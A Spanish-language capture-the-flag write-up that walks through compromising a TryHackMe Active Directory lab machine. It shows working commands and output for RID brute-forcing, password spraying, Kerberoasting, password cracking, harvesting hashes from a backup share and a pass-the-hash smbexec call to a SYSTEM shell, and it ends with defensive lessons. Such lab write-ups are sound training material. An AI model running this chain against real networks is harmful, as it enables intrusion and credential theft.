# Writeup: Soupedecode 01 (TryHackMe — Fácil)

Soupedecode 01 es una máquina **Fácil** de Active Directory sobre **Windows Server 2022** que simula un controlador de dominio (`SOUPEDECODE.LOCAL`). La cadena de compromiso comienza con **acceso SMB anónimo** que permite enumerar recursos compartidos y, mediante **RID brute**, obtener una lista de usuarios del dominio. Un **password spraying** con la técnica *usuario=contraseña* compromete la cuenta `ybob317`, que da acceso al share `Users` y a la flag de usuario. La enumeración posterior revela un **Kerberoasting** sobre `file_svc`, cuya contraseña se crackea con `john`. Con `file_svc` se accede al share `backup`, que contiene un volcado de hashes de cuentas de equipo (`WebServer$`, `DatabaseServer$`, etc.). Uno de esos hashes (`FileServer$`) permite **Pass-the-Hash** y, con `smbexec`, obtener una shell como **`NT AUTHORITY\SYSTEM`**, comprometiendo el dominio.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.66.155.239 -oG allPorts
```

**Resultado (extracto):**

```
PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
49664/tcp open  unknown          syn-ack ttl 126
49667/tcp open  unknown          syn-ack ttl 126
49673/tcp open  unknown          syn-ack ttl 126
49738/tcp open  unknown          syn-ack ttl 126
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,9389,49664,49667,49673,49738 10.66.155.239 -oN targeted
```

**Resultado (extracto):**

```
Host: DC01; OS: Windows
Domain: SOUPEDECODE.LOCAL
Product_Version: 10.0.20348   ← Windows Server 2022
smb2-security-mode:
   3.1.1: Message signing enabled and required
```

**Observaciones clave:**

- Dominio `SOUPEDECODE.LOCAL`, DC `DC01.SOUPEDECODE.LOCAL`.
- **Windows Server 2022** (build 20348).
- **SMB signing requerido** → descartamos NTLM relay.
- **RDP (3389)** abierto, pero no WinRM (5985).
- **ADWS (9389)** abierto, útil para enumeración sigilosa si LDAP estuviera restringido.

---

## Fase 2: Enumeración SMB anónima

Probamos acceso como invitado:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u 'guest' -p ''
```

**Resultado:**

```
SMB  [+] SOUPEDECODE.LOCAL\guest:
```

Enumeramos los shares accesibles:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u 'guest' -p '' --shares
```

**Resultado:**

```
SMB  Share           Permissions     Remark
SMB  -----           -----------     ------
SMB  ADMIN$                          Remote Admin
SMB  backup
SMB  C$                              Default share
SMB  IPC$            READ            Remote IPC
SMB  NETLOGON                        Logon server share
SMB  SYSVOL                          Logon server share
SMB  Users
```

**Hallazgo:** el usuario `guest` tiene acceso de lectura a `IPC$`, pero los shares `backup` y `Users` no muestran permisos explícitos para `guest`. Aun así, el acceso anónimo permite enumerar usuarios mediante RID brute.

---

## Fase 3: Enumeración LDAP

Consultamos los contextos de nombres:

```bash
ldapsearch -x -H ldap://10.66.155.239 -s base namingContexts
```

**Resultado (extracto):**

```
namingContexts: DC=SOUPEDECODE,DC=LOCAL
namingContexts: CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
namingContexts: CN=Schema,CN=Configuration,DC=SOUPEDECODE,DC=LOCAL
namingContexts: DC=DomainDnsZones,DC=SOUPEDECODE,DC=LOCAL
namingContexts: DC=ForestDnsZones,DC=SOUPEDECODE,DC=LOCAL
```

Intentamos una búsqueda anónima sobre el dominio:

```bash
ldapsearch -x -H ldap://10.66.155.239 -b "DC=SOUPEDECODE,DC=LOCAL"
```

**Resultado:**

```
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A58, comment: In order to perform this operation a successful bind must be completed on the connection.
```

**Hallazgo:** LDAP requiere autenticación para consultas sobre el dominio; el acceso anónimo solo permite leer el RootDSE.

---

## Fase 4: Enumeración de usuarios

### 4.1 Kerbrute

Probamos enumeración de usuarios vía Kerberos:

```bash
kerbrute userenum -d SOUPEDECODE.LOCAL --dc 10.66.155.239 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o valid_users.txt
```

**Resultado (extracto):**

```
[+] VALID USERNAME:       admin@SOUPEDECODE.LOCAL
[+] VALID USERNAME:       charlie@SOUPEDECODE.LOCAL
[+] VALID USERNAME:       guest@SOUPEDECODE.LOCAL
[+] VALID USERNAME:       Charlie@SOUPEDECODE.LOCAL
[+] VALID USERNAME:       administrator@SOUPEDECODE.LOCAL
[+] VALID USERNAME:       Admin@SOUPEDECODE.LOCAL
```

### 4.2 AS-REP Roasting

Intentamos extraer hashes AS-REP de los usuarios encontrados:

```bash
impacket-GetNPUsers SOUPEDECODE.LOCAL/ -dc-ip 10.66.155.239 -usersfile valid_users.txt -no-pass -format hashcat -outputfile asrep.txt
```

**Resultado:**

```
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
...
```

**Hallazgo:** ninguno de los usuarios encontrados tiene `DONT_REQ_PREAUTH` habilitado, por lo que el AS-REP Roasting no es viable.

### 4.3 RID Brute

Como `guest` tiene acceso a `IPC$`, podemos enumerar usuarios vía RID brute:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u 'guest' -p '' --rid-brute --log usernames.txt
grep -oE 'SOUPEDECODE\\[^ ]+' usernames.txt | cut -d'\' -f2 | sort -u > valid_users.txt
```

**Resultado (extracto del listado de usuarios):**

```
aaaron589
aadam701
abianca784
acarl237
acarl386
adelia337
admin
Administrator
afiona845
agloria919
...
```

**Hallazgo:** se han obtenido cientos de usuarios con el patrón `[letra][nombre][número]`. Esto sugiere una generación automatizada de cuentas.

### 4.4 Password Spraying (usuario = contraseña)

Probamos a usar cada nombre de usuario como contraseña:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u valid_users.txt -p valid_users.txt --continue-on-success
```

**Resultado (extracto):**

```
SMB  [+] SOUPEDECODE.LOCAL\ybob317:ybob317
```

**Hallazgo:** el usuario `ybob317` tiene como contraseña su propio nombre de usuario. Es un caso típico de contraseña débil generada automáticamente.

---

## Fase 5: Acceso como `ybob317` y flag de usuario

Verificamos el acceso y los shares disponibles:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u ybob317 -p ybob317 --shares
```

**Resultado:**

```
SMB  Share           Permissions
SMB  backup
SMB  IPC$            READ
SMB  NETLOGON        READ
SMB  SYSVOL          READ
SMB  Users           READ
```

Accedemos al share `Users` y leemos la flag:

```bash
smbclient \\\\SOUPEDECODE.LOCAL\\Users -U "ybob317%ybob317"
smb: \> cd ybob317\desktop\
smb: \ybob317\desktop\> dir
smb: \ybob317\desktop\> get user.txt
```

**Resultado (extracto):**

```
user.txt    A    33
```

**Hallazgo:** obtenemos la flag de usuario.

---

## Fase 6: Kerberoasting → `file_svc`

Con `ybob317` autenticado, realizamos Kerberoasting para extraer tickets de servicio de cuentas con SPN:

```bash
nxc ldap DC01.SOUPEDECODE.LOCAL -u ybob317 -p ybob317 --kerberoasting output.txt
```

**Resultado (extracto):**

```
LDAP  [*] sAMAccountName: file_svc, memberOf: [], pwdLastSet: 2024-06-17 13:32:23.726085, lastLogon: <never>
```

**Hallazgo:** la cuenta `file_svc` tiene un SPN y está habilitada. El ticket TGS se ha guardado en `output.txt`.

Crackeamos el hash con `john`:

```bash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt output.txt
```

**Resultado:**

```
Password123!!    (?)
```

**Hallazgo:** la contraseña de `file_svc` es `Password123!!`.

Verificamos el acceso:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u file_svc -p 'Password123!!'
```

**Resultado:**

```
SMB  [+] SOUPEDECODE.LOCAL\file_svc:Password123!!
```

---

## Fase 7: Acceso al share `backup` y extracción de hashes

Enumeramos los shares como `file_svc`:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u file_svc -p 'Password123!!' --shares
```

**Resultado (extracto):**

```
SMB  backup          READ
```

Accedemos al share `backup`:

```bash
smbclient \\\\DC01.SOUPEDECODE.LOCAL\\backup -U 'file_svc%Password123!!'
smb: \> ls
smb: \> get backup_extract.txt
```

**Resultado (extracto del listado):**

```
backup_extract.txt    A    892
```

**Contenido de `backup_extract.txt`:**

```
WebServer$:2119:aad3b435b51404eeaad3b435b51404ee:c47b45f5d4df5a494bd19f13e14f7902:::
DatabaseServer$:2120:aad3b435b51404eeaad3b435b51404ee:406b424c7b483a42458bf6f545c936f7:::
CitrixServer$:2122:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::
FileServer$:2065:aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559:::
MailServer$:2124:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
BackupServer$:2125:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
ApplicationServer$:2126:aad3b435b51404eeaad3b435b51404ee:8cd90ac6cba6dde9d8038b068c17e9f5:::
PrintServer$:2127:aad3b435b51404eeaad3b435b51404ee:b8a38c432ac59ed00b2a373f4f050d28:::
ProxyServer$:2128:aad3b435b51404eeaad3b435b51404ee:4e3f0bb3e5b6e3e662611b1a87988881:::
MonitoringServer$:2129:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::
```

**Hallazgo:** el archivo contiene hashes NT de cuentas de equipo (terminadas en `$`). Extraemos usuarios y hashes:

```bash
cut -d':' -f1 backup_extract.txt > usernames.txt
cut -d':' -f4 backup_extract.txt > hashes.txt
```

---

## Fase 8: Pass-the-Hash como `FileServer$` → SYSTEM

Probamos los hashes contra los usuarios de equipo:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u usernames.txt -H hashes.txt --continue-on-success
```

**Resultado:**

```
SMB  [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559
```

**Hallazgo:** el hash de `FileServer$` es válido. Verificamos privilegios:

```bash
nxc smb DC01.SOUPEDECODE.LOCAL -u FileServer$ -H e41da7e79a4c76dbd9cf79d1cb325559
```

**Resultado:**

```
SMB  [+] SOUPEDECODE.LOCAL\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)
```

**Hallazgo:** `(Pwn3d!)` indica que `FileServer$` tiene privilegios administrativos en el DC. Ejecutamos `smbexec` con Pass-the-Hash para obtener una shell como SYSTEM:

```bash
impacket-smbexec -hashes :e41da7e79a4c76dbd9cf79d1cb325559 SOUPEDECODE.LOCAL/FileServer\$@DC01.SOUPEDECODE.LOCAL
```

**Resultado:**

```
C:\Windows\system32>whoami
nt authority\system
```

**Hallazgo:** acceso como **`NT AUTHORITY\SYSTEM`**. El dominio está completamente comprometido.

---

## 📌 Conclusión

1. **Reconocimiento** → DC `SOUPEDECODE.LOCAL` (WS2022), SMB signing, RDP y ADWS.
2. **Enumeración SMB anónima** → `guest` accede a `IPC$` y permite RID brute.
3. **Enumeración de usuarios** → Kerbrute y RID brute generan una lista de cientos de usuarios con patrón `[letra][nombre][número]`.
4. **Password Spraying** → `ybob317:ybob317` (usuario = contraseña).
5. **Acceso a `Users`** → flag de usuario.
6. **Kerberoasting** → `file_svc:Password123!!`.
7. **Share `backup`** → volcado de hashes de cuentas de equipo.
8. **Pass-the-Hash** → `FileServer$` con privilegios administrativos → `smbexec` → **SYSTEM**.

---

## 📚 Lecciones aprendidas

1. **El acceso anónimo a SMB permite RID brute**  
   Aunque `guest` no tenga permisos sobre shares, si puede enumerar RIDs, obtiene la lista de usuarios del dominio. Restringir `RestrictAnonymous` y el acceso anónimo a `IPC$`.

2. **Las contraseñas basadas en el nombre de usuario son triviales de adivinar**  
   El password spraying con `usuario=contraseña` comprometió `ybob317`. Políticas de contraseñas robustas y únicas son esenciales.

3. **Kerberoasting sigue siendo efectivo**  
   La cuenta `file_svc` tenía un SPN y una contraseña débil (`Password123!!`). Usar contraseñas largas y aleatorias en cuentas de servicio, o migrar a gMSA.

4. **Los shares de backup no deben contener hashes de cuentas de equipo**  
   El archivo `backup_extract.txt` exponía hashes NT de cuentas de equipo. Un solo hash (`FileServer$`) otorgó privilegios administrativos en el DC. Proteger los backups y rotar las contraseñas de las cuentas de equipo.

5. **Pass-the-Hash con cuentas de equipo compromete el dominio**  
   Las cuentas de equipo con privilegios administrativos en el DC son un objetivo de alto valor. Auditar los permisos de las cuentas de equipo y restringir su acceso.
